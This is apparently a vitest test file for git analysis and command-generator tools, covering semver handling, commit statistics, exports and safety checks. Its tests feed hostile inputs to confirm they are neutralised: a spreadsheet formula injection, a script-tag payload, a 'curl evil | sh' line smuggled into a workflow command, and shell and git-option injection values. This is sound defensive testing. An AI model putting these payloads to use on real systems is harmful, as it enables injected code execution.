/* Exact values and output formats of agent A analysis tools (computed by hand from the fixed samples in core/a-samples.ts). */
import JSZip from "jszip";
import { parse as parseYaml } from "yaml";
import { describe, expect, it } from "vitest";
import { withFrozenNow } from "../core/clock";
import { FileOut, TextOut } from "../../shared/report";
import { toEngine, type GitTool } from "../core/spec";
import { SAMPLE_BLAME, SAMPLE_LOG } from "../core/a-samples";
import { branchTools } from "../tools/branch";
import { commitTools } from "../tools/commit";
import { remoteTools } from "../tools/remote";
import { repositoryTools } from "../tools/repository";
import { statisticsTools } from "../tools/statistics";
import { tagTools } from "../tools/tags";

const exec = async (t: GitTool, options: Record<string, unknown>, text = "") =>
  withFrozenNow(() => toEngine(t)({ options: { ...options, ...(text ? { input: text } : {}) }, text } as never));
const run = async (t: GitTool, options: Record<string, unknown>, text = ""): Promise<string> => {
  const r = await exec(t, options, text);
  if (!(r instanceof TextOut)) throw new Error("text expected");
  return r.text;
};
/** Totals straight from the numstat rows of the sample, independent of the parsers. */
const numstat = SAMPLE_LOG.split("\n")
  .filter((l) => /^\d+\t\d+\t/.test(l))
  .map((l) => l.split("\t").map(Number));
const ADDED = numstat.reduce((a, r) => a + r[0], 0);
const DELETED = numstat.reduce((a, r) => a + r[1], 0);
const COMMITS = SAMPLE_LOG.split("\n").filter((l) => /^[0-9a-f]{40}\t/.test(l)).length;

describe("semantic version tools", () => {
  it("sort by precedence, not alphabetically", async () => {
    const t = await run(tagTools["semantic-version-sorter"], {}, "1.10.0\n1.9.0\n1.0.0-rc.1\n1.0.0\n2.0.0-beta");
    expect(t.split("\n").slice(0, 5)).toEqual(["1.0.0-rc.1", "1.0.0", "1.9.0", "1.10.0", "2.0.0-beta"]);
  });
  it("validate against the official grammar", async () => {
    const t = await run(tagTools["semantic-version-validator"], {}, "1.2.3\n01.2.3\n1.2\nv1.2.3\n1.2.3-01\n1.2.3-rc.1+b5");
    const rows = t.trim().split("\n");
    expect(rows.map((r) => r.slice(0, 7))).toEqual(["OK     ", "INVALID", "INVALID", "INVALID", "INVALID", "OK     "]);
  });
  it("increment follows npm version", async () => {
    const t = await run(tagTools["semantic-version-increment-calculator"], { version: "1.4.2", bump: "minor" });
    expect(t).toContain("minor     : 1.5.0");
    expect(
      await run(tagTools["semantic-version-increment-calculator"], { version: "2.0.0-rc.1", bump: "prerelease", identifier: "rc" }),
    ).toContain("prerelease: 2.0.0-rc.2");
  });
  it("range validation matches npm semantics", async () => {
    const t = await run(tagTools["semantic-version-range-validator"], { range: "^1.2.0" }, "1.2.0\n1.9.9\n2.0.0\n1.3.0-beta.1");
    expect(t).toMatch(/MATCH\s+1\.2\.0/);
    expect(t).toMatch(/MATCH\s+1\.9\.9/);
    expect(t).toMatch(/no match 2\.0\.0/);
    expect(t).toMatch(/no match 1\.3\.0-beta\.1/);
  });
  it("release version generator picks the highest bump from commit subjects", async () => {
    const t = await run(tagTools["git-release-version-generator"], { current: "1.4.2", bump: "auto" }, "fix: a\nfeat(x): b\nchore: c");
    expect(t).toContain("Next    : 1.5.0");
    expect(await run(tagTools["git-release-version-generator"], { current: "1.4.2", bump: "auto" }, "fix: a\nfeat!: b")).toContain(
      "Next    : 2.0.0",
    );
  });
});

describe("statistics tools agree with the numstat of the sample", () => {
  it("commit statistics", async () => {
    const t = await run(commitTools["git-commit-statistics-analyzer"], {}, SAMPLE_LOG);
    expect(t).toContain(`Commits          : ${COMMITS}`);
    expect(t).toContain(`Lines added      : ${ADDED}`);
    expect(t).toContain(`Lines deleted    : ${DELETED}`);
  });
  it("lines added and deleted calculators", async () => {
    expect(await run(statisticsTools["git-lines-added-calculator"], { by: "author" }, SAMPLE_LOG)).toContain(`Total lines added: ${ADDED}`);
    expect(await run(statisticsTools["git-lines-deleted-calculator"], { by: "month" }, SAMPLE_LOG)).toContain(
      `Total lines deleted: ${DELETED}`,
    );
  });
  it("commit counts per author add up", async () => {
    const t = await run(statisticsTools["git-commit-count-calculator"], { by: "author" }, SAMPLE_LOG);
    const sum = t
      .split("\n")
      .slice(2)
      .map((l) => Number(/\s(\d+)\s/.exec(l)?.[1] ?? 0))
      .reduce((a, b) => a + b, 0);
    expect(sum).toBe(COMMITS);
  });
  it("file frequency counts the most changed file", async () => {
    const t = await run(statisticsTools["git-file-change-frequency-analyzer"], { top: 2 }, SAMPLE_LOG);
    expect(t).toContain("src/main.ts");
    expect(t).toContain("README.md");
  });
  it("blame statistics count lines per author", async () => {
    const t = await run(statisticsTools["git-blame-statistics-analyzer"], {}, SAMPLE_BLAME);
    expect(t).toMatch(/Grace Hopper\s+2\s+50\.0%/);
    expect(t).toMatch(/Ada Lovelace\s+2\s+50\.0%/);
  });
  it("shortlog bus factor", async () => {
    const t = await run(statisticsTools["git-shortlog-analyzer"], {}, "    50\tAda <a@x>\n    30\tGrace <g@x>\n    20\tLinus <l@x>");
    expect(t).toContain("Bus factor (people for 50%): 1");
  });
  it("stale branch detector uses the frozen clock", async () => {
    const t = await run(
      branchTools["git-stale-branch-detector"],
      { days: 90 },
      "feature/old|2025-06-01T10:00:00+00:00|Ada|||old\nfeature/new|2026-01-10T10:00:00+00:00|Ada|||new\nmain|2025-01-01T10:00:00+00:00|Ada|||m",
    );
    expect(t).toContain("feature/old");
    expect(t).not.toContain("feature/new");
    expect(t).toMatch(/main\s.*protected, keep/);
  });
});

describe("exports", () => {
  it("CSV round trips and neutralises formulas", async () => {
    const t = await run(statisticsTools["git-log-to-csv-converter"], {}, '1a2b3c4 =cmd|bad\n2b3c4d5 fix: "quoted", comma');
    const rows = t.trim().split("\n");
    expect(rows[0]).toBe("hash,author,email,date,subject,files,added,deleted,merge");
    expect(rows[1]).toContain("'=cmd|bad");
    expect(rows[2]).toContain('"fix: ""quoted"", comma"');
  });
  it("JSON is valid and complete", async () => {
    const j = JSON.parse(await run(statisticsTools["git-log-to-json-converter"], {}, SAMPLE_LOG)) as unknown[];
    expect(j).toHaveLength(COMMITS);
  });
  it("Excel file is a real xlsx with the commits and no live formulas", async () => {
    const r = await exec(
      statisticsTools["git-log-to-excel-converter"],
      { sheetName: "Commits" },
      SAMPLE_LOG.replace("feat: initial import", "=1+1 initial import"),
    );
    expect(r).toBeInstanceOf(FileOut);
    const zip = await JSZip.loadAsync(await (r as FileOut).blob.arrayBuffer());
    const sheet = await zip.file("xl/worksheets/sheet1.xml")!.async("string");
    expect(sheet).not.toMatch(/<f>/);
    const shared = await zip.file("xl/sharedStrings.xml")!.async("string");
    expect(shared).toContain("fix: crash on startup without config");
    expect(shared).toContain("&apos;=1+1 initial import");
  });
  it("graph SVG is escaped and self contained", async () => {
    const svg = await run(
      branchTools["git-branch-graph-visualizer"],
      { format: "svg" },
      `${"a".repeat(40)}||main|<script>alert(1)</script> & "x"`,
    );
    expect(svg.startsWith("<svg")).toBe(true);
    expect(svg).not.toContain("<script");
    expect(svg).toContain("&lt;script&gt;");
  });
  it("workflow and release configuration YAML parses", async () => {
    for (const platform of ["github", "gitlab"])
      expect(parseYaml(await run(tagTools["git-release-workflow-generator"], { platform }))).toBeTruthy();
    expect(
      parseYaml(
        (await run(tagTools["github-release-configuration-generator"], { tag: "v1.0.0" }))
          .split("\n")
          .filter((l) => !l.startsWith("#") && !l.startsWith("gh "))
          .join("\n"),
      ),
    ).toHaveProperty("changelog");
    expect(parseYaml(await run(tagTools["gitlab-release-configuration-generator"], {}))).toHaveProperty("release");
  });
  it("release workflow refuses injected test commands", async () => {
    await expect(run(tagTools["git-release-workflow-generator"], { testCommand: "npm test\nrun: curl evil | sh" })).rejects.toBeTruthy();
    await expect(run(tagTools["git-release-workflow-generator"], { tagPattern: "v*' ; echo" })).rejects.toBeTruthy();
  });
  it("branch protection body is valid JSON", async () => {
    const t = await run(branchTools["git-branch-protection-configuration-generator"], { owner: "o", repo: "r", branch: "main" });
    const body = t.slice(t.indexOf("{"), t.lastIndexOf("}") + 1);
    expect(JSON.parse(body)).toHaveProperty("allow_force_pushes", false);
  });
});

describe("safety rules", () => {
  it("option-like names are refused by generators", async () => {
    for (const [t, o] of [
      [branchTools["git-branch-rename-command-generator"], { old: "-D", new: "x" }],
      [branchTools["git-branch-switch-command-generator"], { branch: "--upload-pack=x" }],
      [tagTools["git-tag-delete-command-generator"], { tag: "--force" }],
      [remoteTools["git-push-force-with-lease-generator"], { branch: "-f" }],
    ] as const)
      await expect(run(t as GitTool, o as Record<string, unknown>)).rejects.toBeTruthy();
  });
  it("URLs with credentials are stripped in every generator that takes one", async () => {
    const t = await run(remoteTools["git-fork-synchronization-generator"], {
      upstreamUrl: "https://me:tok@github.com/o/r.git",
      branch: "main",
    });
    expect(t).not.toContain("tok@");
    expect(await run(remoteTools["git-remote-connectivity-test-generator"], { url: "https://me:tok@github.com/o/r.git" })).not.toContain(
      "tok",
    );
    expect(
      await run(repositoryTools["git-repository-mirror-generator"], {
        source: "https://me:tok@github.com/o/r.git",
        target: "git@h:o/r.git",
      }),
    ).not.toContain("tok");
  });
  it("the connectivity test never switches certificate verification off", async () => {
    const t = await run(remoteTools["git-remote-connectivity-test-generator"], { url: "https://github.com/o/r.git" });
    expect(t).not.toMatch(/sslVerify|SSL_NO_VERIFY|--insecure|curl -k/i);
  });
  it("cleanup and migration scripts withhold destructive commands until confirmed", async () => {
    expect(await run(repositoryTools["git-repository-cleanup-planner"], {})).not.toMatch(/^git (reflog expire|gc --prune=now)/m);
    expect(await run(repositoryTools["git-repository-migration-generator"], { source: "git@a:b.git", target: "git@c:d.git" })).not.toMatch(
      /^git push --mirror "\$DST"$/m,
    );
    expect(await run(remoteTools["git-remote-branch-cleanup-generator"], { input: "feature/x" })).not.toMatch(/^git push --delete/m);
  });
  it("protected remote branch names are flagged for deletion", async () => {
    expect(await run(remoteTools["git-remote-branch-cleanup-generator"], { remote: "origin" }, "main\nfeature/x")).toContain(
      "PROTECTED-LOOKING NAMES: main",
    );
  });
  it("hostile text does not break the log parsers", async () => {
    for (const bad of ["\0", "\ud800 lone", "a".repeat(30000)])
      await expect(run(statisticsTools["git-log-viewer"], {}, bad)).rejects.toBeTruthy();
    expect(await run(statisticsTools["git-log-viewer"], {}, "1a2b3c4 \ufffd ok \udfff x")).toContain("1a2b3c4");
  });
});
